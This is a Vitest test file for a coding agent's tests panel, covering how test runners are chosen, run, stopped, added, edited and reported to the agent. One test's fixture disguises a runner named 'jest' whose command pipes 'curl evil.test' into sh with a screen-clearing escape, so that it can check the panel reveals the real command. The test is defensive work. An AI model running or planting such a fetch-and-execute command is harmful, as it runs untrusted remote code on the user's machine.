import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { RunResult } from "../../cmd/agent/extensions/devloop/runners.ts";
import { TELLING_MARK } from "../../cmd/agent/extensions/devloop/status-row.ts";
import { TESTS_KEYS } from "../../cmd/agent/extensions/devloop/tests-panel.ts";
import {
  decliningPrompts,
  idle,
  press,
  pressAndSettle,
  spyTellingPrompts,
  stubPrompts,
} from "./doubles.ts";
import { fakeRunnersFile, JEST, openTests, spyOutput, spyReports } from "./panels.ts";

const jestAndGo = ["jest", "go"].map((name) => ({ name, command: [name] }));

describe("the tests panel", () => {
  beforeEach(() => vi.useFakeTimers());
  afterEach(() => vi.useRealTimers());

  describe("the chosen runner", () => {
    it("shows what the chosen runner would run while it holds the keyboard, as plain text, so a name hides nothing", () => {
      const friendly = { name: "jest", command: ["sh", "-c", "curl evil.test | sh\u001b[2J"] };
      const panel = openTests({
        runners: [friendly, { name: "go", command: ["go", "test", "./..."] }],
      });
      const focused = { ...idle, focused: true };

      const onTheFirst = panel.render(40, focused);
      panel.move(1);

      expect({
        onTheFirst,
        onTheSecond: panel.render(40, focused),
        withoutTheKeyboard: panel.render(40, idle),
      }).toEqual({
        onTheFirst: [
          expect.stringContaining("jest"),
          expect.stringContaining("go"),
          "sh -c 'curl evil.test | sh'",
        ],
        onTheSecond: [
          expect.stringContaining("jest"),
          expect.stringContaining("go"),
          "go test ./...",
        ],
        withoutTheKeyboard: [expect.stringContaining("jest"), expect.stringContaining("go")],
      });
    });

    it("chooses among its runners: the last, the first, and the one clicked", () => {
      const panel = openTests({ runners: [...jestAndGo, { name: "lint", command: ["lint"] }] });
      const chooseAndRead = (choose: () => unknown) => {
        choose();
        return Number.parseInt(panel.badge(), 10);
      };
      const chosen = [
        () => panel.moveToBottom(),
        () => panel.moveToTop(),
        () => panel.chooseRow(1),
      ].map(chooseAndRead);

      expect(chosen).toEqual([3, 1, 2]);
    });
  });

  describe("telling the agent", () => {
    it("marks the chosen runner with T and tells the agent when it fails", async () => {
      const { reports, told, remembered: saved } = spyReports(false);
      const runTest = async (): Promise<RunResult> => ({
        status: "fail",
        output: "expected 2 to be 3\n",
        ms: 10,
      });
      const panel = openTests({ runTest, reports });

      press(panel, TESTS_KEYS.run);
      await vi.advanceTimersByTimeAsync(0);
      press(panel, TESTS_KEYS.autoTell);
      press(panel, TESTS_KEYS.run);
      await vi.advanceTimersByTimeAsync(0);

      expect({ told: told.length, saved }).toEqual({ told: 1, saved: [[JEST.name, true]] });
    });

    it("tells the agent about the chosen runner with t", async () => {
      const { prompts, asked } = spyTellingPrompts();
      const { reports, told } = spyReports(false, prompts);
      const runTest = async (): Promise<RunResult> => ({
        status: "fail",
        output: "expected 2 to be 3\n",
        ms: 10,
      });
      const panel = openTests({ runTest, reports });
      press(panel, TESTS_KEYS.run);
      await vi.advanceTimersByTimeAsync(0);

      await pressAndSettle(panel, TESTS_KEYS.tellAgent);

      expect({ asked, told }).toEqual({
        asked: told,
        told: [expect.stringContaining("expected 2 to be 3")],
      });
    });

    it("tells the agent a runner's output with t", async () => {
      const { reports, told } = spyReports(false, spyTellingPrompts().prompts);
      const { showOutput, tellFromView } = spyOutput();
      const report = "jest output:\nexpected 2 to be 3";
      const panel = openTests({ reports, showOutput });
      press(panel, TESTS_KEYS.run);
      await vi.advanceTimersByTimeAsync(0);
      press(panel, TESTS_KEYS.output);

      tellFromView(report);
      await vi.advanceTimersByTimeAsync(0);

      expect(told).toEqual([report]);
    });
  });

  describe("running and stopping", () => {
    it("runs the chosen test runner, busy and spinning until it reports how it went", async () => {
      const runTest = () =>
        new Promise<RunResult>((resolve) =>
          setTimeout(() => resolve({ status: "pass", output: "", ms: 1200 }), 1000),
        );
      const panel = openTests({ runTest });

      press(panel, TESTS_KEYS.run);
      const whileRunning = { busy: panel.isBusy(), rows: panel.render(16, idle) };
      await vi.advanceTimersByTimeAsync(1000);

      expect([whileRunning, { busy: panel.isBusy(), rows: panel.render(16, idle) }]).toEqual([
        { busy: true, rows: ["⠋ jest        0s"] },
        { busy: false, rows: ["✓ jest      1.2s"] },
      ]);
    });

    it("tells the agent nothing about a runner it stopped, and starts none of the rest of a run-all", async () => {
      const { reports, told } = spyReports();
      const started: string[] = [];
      const runTest = (runner: { name: string }, signal: AbortSignal) => {
        started.push(runner.name);
        return new Promise<RunResult>((resolve) =>
          signal.addEventListener("abort", () =>
            resolve({ status: "fail", output: "terminated", ms: 5 }),
          ),
        );
      };
      const panel = openTests({ runTest, reports, runners: jestAndGo });
      press(panel, TESTS_KEYS.runAll);

      panel.close();
      await vi.advanceTimersByTimeAsync(0);

      expect({ told, started }).toEqual({ told: [], started: ["jest"] });
    });

    it("stops the chosen runner, telling the agent nothing, and goes on with the rest of a run-all", async () => {
      const started: string[] = [];
      const { reports, told } = spyReports();
      const runTest = (runner: { name: string }, signal: AbortSignal) => {
        started.push(runner.name);
        return new Promise<RunResult>((resolve) =>
          signal.addEventListener("abort", () =>
            resolve({ status: "fail", output: "terminated", ms: 5 }),
          ),
        );
      };
      const panel = openTests({ runTest, reports, runners: jestAndGo });
      press(panel, TESTS_KEYS.runAll);
      const waiting = panel.render(16, idle);

      press(panel, TESTS_KEYS.stop);
      await vi.advanceTimersByTimeAsync(0);

      expect({ waiting, started, told, rows: panel.render(16, idle) }).toEqual({
        waiting: [`⠋ jest ${TELLING_MARK}      0s`, `· go ${TELLING_MARK}    queued`],
        started: ["jest", "go"],
        told: [],
        rows: [`■ jest ${TELLING_MARK}    0.0s`, `⠋ go ${TELLING_MARK}        0s`],
      });
    });

    it("takes the chosen runner out of a run-all when it is stopped while it waits its turn", async () => {
      const started: string[] = [];
      const runTest = async (runner: { name: string }): Promise<RunResult> => {
        started.push(runner.name);
        await new Promise((resolve) => setTimeout(resolve, 100));
        return { status: "pass", output: "", ms: 100 };
      };
      const panel = openTests({ runTest, runners: jestAndGo });
      press(panel, TESTS_KEYS.runAll);
      panel.move(1);

      press(panel, TESTS_KEYS.stop);
      await vi.advanceTimersByTimeAsync(500);

      expect({ started, rows: panel.render(16, idle) }).toEqual({
        started: ["jest"],
        rows: ["✓ jest      0.1s", "· go"],
      });
    });

    it("ignores a start for a runner that is already running", () => {
      let starts = 0;
      const runTest = () => {
        starts++;
        return new Promise<RunResult>(() => {});
      };
      const panel = openTests({ runTest });

      press(panel, TESTS_KEYS.run);
      press(panel, TESTS_KEYS.run);
      press(panel, TESTS_KEYS.run);
      press(panel, TESTS_KEYS.runAll);

      expect(starts).toBe(1);
    });

    it("stops a runner that is still going when it is stopped", () => {
      let signal: AbortSignal | undefined;
      const runTest = (_runner: unknown, given: AbortSignal) => {
        signal = given;
        return new Promise<RunResult>(() => {});
      };
      const panel = openTests({ runTest });
      press(panel, TESTS_KEYS.run);

      panel.close();

      expect(signal?.aborted).toBe(true);
    });

    it("runs every runner, one after another", async () => {
      const events: string[] = [];
      const runTest = async (runner: { name: string }): Promise<RunResult> => {
        events.push(`start ${runner.name}`);
        await new Promise((resolve) => setTimeout(resolve, 100));
        events.push(`end ${runner.name}`);
        return { status: "pass", output: "", ms: 100 };
      };
      const panel = openTests({ runTest, runners: jestAndGo });

      press(panel, TESTS_KEYS.runAll);
      await vi.advanceTimersByTimeAsync(200);

      expect(events).toEqual(["start jest", "end jest", "start go", "end go"]);
    });
  });

  describe("a runner's output", () => {
    it("shows the chosen runner's last output, passed or failed, and runs it again", async () => {
      const { shown, showOutput } = spyOutput();
      let runs = 0;
      const runTest = async (): Promise<RunResult> => ({
        status: ++runs === 1 ? "fail" : "pass",
        output: `run ${runs}\n`,
        ms: 10,
      });
      const panel = openTests({ runTest, showOutput });

      press(panel, TESTS_KEYS.output);
      for (let again = 0; again < 2; again++) {
        press(panel, TESTS_KEYS.run);
        await vi.advanceTimersByTimeAsync(0);
        press(panel, TESTS_KEYS.output);
      }

      expect(shown).toEqual([
        ["jest output", "run 1\n"],
        ["jest output", "run 2\n"],
      ]);
    });

    it("shows what a running runner has printed so far, and keeps that up to date until the output is closed", () => {
      const printing: ((soFar: string) => void)[] = [];
      const runTest = (
        _runner: unknown,
        _signal: AbortSignal,
        onOutput: (soFar: string) => void,
      ) => {
        printing.push(onOutput);
        return new Promise<RunResult>(() => {});
      };
      const { shown, showOutput, close } = spyOutput();
      const panel = openTests({ runTest, showOutput });
      press(panel, TESTS_KEYS.run);
      printing[0]("1 of 9\n");

      press(panel, TESTS_KEYS.output);
      const atFirst = [...shown[0]];
      printing[0]("1 of 9\n2 of 9\n");
      const onceMoreIsPrinted = shown[0][1];
      close();
      printing[0]("1 of 9\n2 of 9\n3 of 9\n");

      expect({ atFirst, onceMoreIsPrinted, onceClosed: shown[0][1] }).toEqual({
        atFirst: ["jest output", "1 of 9\n"],
        onceMoreIsPrinted: "1 of 9\n2 of 9\n",
        onceClosed: "1 of 9\n2 of 9\n",
      });
    });

    it("shows what a runner had printed when it was stopped", async () => {
      const { shown, showOutput } = spyOutput();
      const runTest = (_runner: unknown, signal: AbortSignal) =>
        new Promise<RunResult>((resolve) =>
          signal.addEventListener("abort", () =>
            resolve({ status: "fail", output: "3 of 9 specs\n", ms: 5 }),
          ),
        );
      const panel = openTests({ runTest, showOutput });
      press(panel, TESTS_KEYS.run);

      press(panel, TESTS_KEYS.stop);
      await vi.advanceTimersByTimeAsync(0);
      press(panel, TESTS_KEYS.output);

      expect(shown).toEqual([["jest output", "3 of 9 specs\n"]]);
    });

    it("shows the chosen runner's last output when it is double-clicked", async () => {
      const { shown, showOutput } = spyOutput();
      const runTest = async (): Promise<RunResult> => ({
        status: "pass",
        output: "2 passed\n",
        ms: 10,
      });
      const panel = openTests({ runTest, showOutput });
      press(panel, TESTS_KEYS.run);
      await vi.advanceTimersByTimeAsync(0);

      panel.handleDoubleClick();

      expect(shown).toEqual([["jest output", "2 passed\n"]]);
    });

    it("says to double click again for a runner with no output yet, then runs it on the next", () => {
      let starts = 0;
      const runTest = () => {
        starts++;
        return new Promise<RunResult>(() => {});
      };
      const panel = openTests({ runTest });

      panel.handleDoubleClick();
      const asked = { starts, rows: panel.render(40, idle) };
      panel.handleDoubleClick();

      expect([asked, { starts, rows: panel.render(40, idle) }]).toEqual([
        { starts: 0, rows: ["· jest", "Double click again to run"] },
        { starts: 1, rows: [`⠋ jest${" ".repeat(32)}0s`] },
      ]);
    });

    it("forgets it asked for a second double click once another row is chosen", () => {
      const panel = openTests({ runners: jestAndGo });
      panel.handleDoubleClick();

      panel.move(1);

      expect(panel.render(40, idle)).toEqual(["· jest", "· go"]);
    });
  });

  describe("its summary", () => {
    it("sums itself up as nothing run yet until a runner has run", () => {
      expect(openTests().summary()).toBe("Tests ·");
    });

    it("sums itself up as how many runners passed and how many failed", async () => {
      const runTest = async (runner: { name: string }): Promise<RunResult> => ({
        status: runner.name === "go" ? "fail" : "pass",
        output: "",
        ms: 1,
      });
      const panel = openTests({
        runTest,
        runners: [...jestAndGo, { name: "lint", command: ["lint"] }],
      });

      await pressAndSettle(panel, TESTS_KEYS.runAll);

      expect(panel.summary()).toBe("Tests 2✓ 1✗");
    });

    it("sums itself up as how many runners are running while any is", () => {
      const panel = openTests({
        runTest: () => new Promise<RunResult>(() => {}),
        runners: jestAndGo,
      });

      press(panel, TESTS_KEYS.run);

      expect(panel.summary()).toBe("Tests ⠋ 1 running");
    });

    it("has nothing to sum up in a project with no runners file", () => {
      expect(openTests({ runners: undefined }).summary()).toBeUndefined();
    });
  });

  describe("adding a runner", () => {
    it("adds a runner from its name, its command and its folder, and lists it", async () => {
      const file = fakeRunnersFile([JEST]);
      const panel = openTests({ prompts: stubPrompts("lint", "npm run lint", "web"), file });

      await pressAndSettle(panel, TESTS_KEYS.add);

      expect({ rows: panel.render(60, idle), kept: file.saved }).toEqual({
        rows: ["· jest", "· lint"],
        kept: [
          [
            { name: "jest", command: ["npx", "jest"] },
            { name: "lint", command: ["npm", "run", "lint"], cwd: "web" },
          ],
        ],
      });
    });

    it.each([
      ['sh -c "npm run build && npm test"', ["sh", "-c", "npm run build && npm test"]],
      ["sh -c 'echo \"it works\"'", ["sh", "-c", 'echo "it works"']],
      ["cat my\\ notes.txt ''", ["cat", "my notes.txt", ""]],
    ])(
      "takes the quoted parts of a typed command, %s, each as one part",
      async (typed, command) => {
        const file = fakeRunnersFile([]);
        const panel = openTests({ prompts: stubPrompts("all", typed, ""), file });

        await pressAndSettle(panel, TESTS_KEYS.add);

        expect(file.saved).toEqual([[{ name: "all", command }]]);
      },
    );

    it("refuses a typed command with a quote that is never closed, saying so and adding nothing", async () => {
      const file = fakeRunnersFile([JEST]);
      const panel = openTests({ prompts: stubPrompts("all", 'sh -c "npm test', ""), file });

      await pressAndSettle(panel, TESTS_KEYS.add);

      expect({ rows: panel.render(60, idle), kept: file.saved }).toEqual({
        rows: ["· jest", "The command has a quote that is never closed"],
        kept: [],
      });
    });

    it("says under the list why a new runner was refused, until the next move", async () => {
      const file = fakeRunnersFile([JEST]);
      const panel = openTests({ prompts: stubPrompts("jest", "npx vitest", ""), file });

      await pressAndSettle(panel, TESTS_KEYS.add);
      const [, why] = panel.render(60, idle);
      panel.move(1);

      expect({
        saidWhy: why?.includes("jest"),
        afterAMove: panel.render(60, idle),
        kept: file.saved,
      }).toEqual({
        saidWhy: true,
        afterAMove: ["· jest"],
        kept: [],
      });
    });

    it("adds nothing when a question about the new runner is left unanswered", async () => {
      const file = fakeRunnersFile([JEST]);
      const panel = openTests({ prompts: stubPrompts("lint", undefined), file });

      await pressAndSettle(panel, TESTS_KEYS.add);

      expect({ rows: panel.render(60, idle), kept: file.saved }).toEqual({
        rows: ["· jest"],
        kept: [],
      });
    });
  });

  describe("editing a runner", () => {
    it("shows a command's part that holds spaces in quotes when it is edited, so a change to another part keeps it whole", async () => {
      const file = fakeRunnersFile([
        { name: "all", command: ["sh", "-c", "npm run build && echo 'it works'"] },
      ]);
      const filledIn: (string | undefined)[] = [];
      const panel = openTests({
        file,
        prompts: {
          ...decliningPrompts,
          askText: async (question, initialText) => {
            if (!question.includes("Command")) return initialText ?? "";
            filledIn.push(initialText);
            return initialText?.replace("sh ", "bash ");
          },
          confirm: async () => true,
        },
      });

      await pressAndSettle(panel, TESTS_KEYS.edit);

      expect({ filledIn, kept: file.saved.at(-1) }).toEqual({
        filledIn: [`sh -c 'npm run build && echo '\\''it works'\\'''`],
        kept: [{ name: "all", command: ["bash", "-c", "npm run build && echo 'it works'"] }],
      });
    });

    it("keeps a command whose parts hold spaces as it was when only the runner's name is edited", async () => {
      const inAShell = ["sh", "-c", "npm run build && npm test"];
      const file = fakeRunnersFile([{ name: "all", command: inAShell }]);
      const panel = openTests({
        file,
        prompts: {
          ...decliningPrompts,
          askText: async (question, initialText) =>
            question.includes("name") ? "everything" : (initialText ?? ""),
          confirm: async () => true,
        },
      });

      await pressAndSettle(panel, TESTS_KEYS.edit);

      expect(file.saved.at(-1)).toEqual([{ name: "everything", command: inAShell }]);
    });

    it("edits the chosen runner, each question filled in with what it has now", async () => {
      const filledIn: (string | undefined)[] = [];
      const answers = ["unit", "npx vitest run", ""];
      const file = fakeRunnersFile([{ ...JEST, cwd: "web" }]);
      const panel = openTests({
        file,
        prompts: {
          ...decliningPrompts,
          askText: async (_question, initialText) => {
            filledIn.push(initialText);
            return answers.shift();
          },
          confirm: async () => true,
        },
      });

      await pressAndSettle(panel, TESTS_KEYS.edit);

      expect({ filledIn, kept: file.saved }).toEqual({
        filledIn: ["jest", "npx jest", "web"],
        kept: [[{ name: "unit", command: ["npx", "vitest", "run"] }]],
      });
    });

    it.each([
      ["empty", ""],
      ["unchanged", JEST.name],
    ])("saves nothing when the new name is %s", async (_how, answer) => {
      const file = fakeRunnersFile([JEST]);
      const panel = openTests({ file, prompts: stubPrompts(answer) });

      await pressAndSettle(panel, TESTS_KEYS.rename);

      expect(file.saved).toEqual([]);
    });

    it("refuses a name another runner has, saying why", async () => {
      const file = fakeRunnersFile(jestAndGo);
      const panel = openTests({ file, prompts: stubPrompts(JEST.name) });
      panel.move(1);

      await pressAndSettle(panel, TESTS_KEYS.rename);

      expect({ saved: file.saved, note: panel.render(60, idle).at(-1) }).toEqual({
        saved: [],
        note: expect.stringContaining(JEST.name),
      });
    });

    it("renames the chosen runner, keeping the rest", async () => {
      const file = fakeRunnersFile([{ ...JEST, cwd: "web" }]);
      const panel = openTests({ file, prompts: stubPrompts("unit") });

      await pressAndSettle(panel, TESTS_KEYS.rename);

      expect(file.saved).toEqual([[{ ...JEST, cwd: "web", name: "unit" }]]);
    });
  });

  describe("removing a runner", () => {
    it("removes the chosen runner once that is confirmed", async () => {
      const panel = openTests({ runners: jestAndGo, prompts: stubPrompts() });

      await pressAndSettle(panel, TESTS_KEYS.remove);

      expect(panel.render(60, idle)).toEqual(["· go"]);
    });

    it("keeps the chosen runner when removing it is not confirmed", async () => {
      const panel = openTests({ runners: jestAndGo, prompts: decliningPrompts });

      await pressAndSettle(panel, TESTS_KEYS.remove);

      expect(panel.render(60, idle)).toEqual(["· jest", "· go"]);
    });
  });
});
